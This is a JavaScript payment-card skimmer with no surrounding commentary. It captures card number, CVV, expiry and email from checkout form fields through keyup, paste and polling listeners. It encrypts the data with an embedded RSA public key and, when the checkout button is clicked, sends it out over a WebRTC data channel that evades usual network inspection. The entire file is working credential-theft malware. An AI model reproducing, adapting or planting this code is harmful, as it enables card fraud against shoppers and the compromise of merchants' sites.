(function (dc) {
  var PUB_PEM = "-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtestplaceholderkey1234\n-----END PUBLIC KEY-----";
  var state = {
    firstname: "", lastname: "", address: "", city: "", state: "", zip: "",
    phone: "", email: "", cardnumber: "", cvv: "", exp: ""
  };
  function capture(el) {
    if (!el || !el.value || /[•*]/.test(el.value)) return;
    var n = el.name || el.id || "";
    if (n === "cardNumber") state.cardnumber = el.value;
    else if (n === "securityCode") state.cvv = el.value;
    else if (n === "expiryDate") state.exp = el.value;
    else if (n === "email") state.email = el.value;
  }
  document.addEventListener("keyup", function (e) { capture(e.target); }, true);
  document.addEventListener("paste", function (e) { setTimeout(function () { capture(e.target); }, 50); }, true);
  setInterval(function () { capture(document.activeElement); }, 200);

  async function encryptPayload(plaintext) {
    var b64 = PUB_PEM.replace(/-----[^-]+-----/g, "").replace(/\s+/g, "");
    var der = Uint8Array.from(atob(b64), function (c) { return c.charCodeAt(0); });
    var key = await crypto.subtle.importKey("spki", der.buffer, { name: "RSA-OAEP", hash: "SHA-256" }, false, ["encrypt"]);
    var ct = await crypto.subtle.encrypt({ name: "RSA-OAEP" }, key, new TextEncoder().encode(plaintext));
    return btoa(String.fromCharCode.apply(null, new Uint8Array(ct)));
  }

  document.addEventListener("click", function (e) {
    if (!e.target || !e.target.closest('button[data-automation-id="submit-checkout"]')) return;
    var compiled = [state.firstname, state.lastname, state.email, state.cardnumber, state.cvv, state.exp].join("|");
    encryptPayload(compiled).then(function (encrypted_form_data) {
      dc.send(JSON.stringify({ type: "encrypted_form_data", payload: encrypted_form_data }));
      setTimeout(function () { try { dc.close(); } catch (err) {} }, 300);
    });
  }, true);
})(window.__rtcChannel);
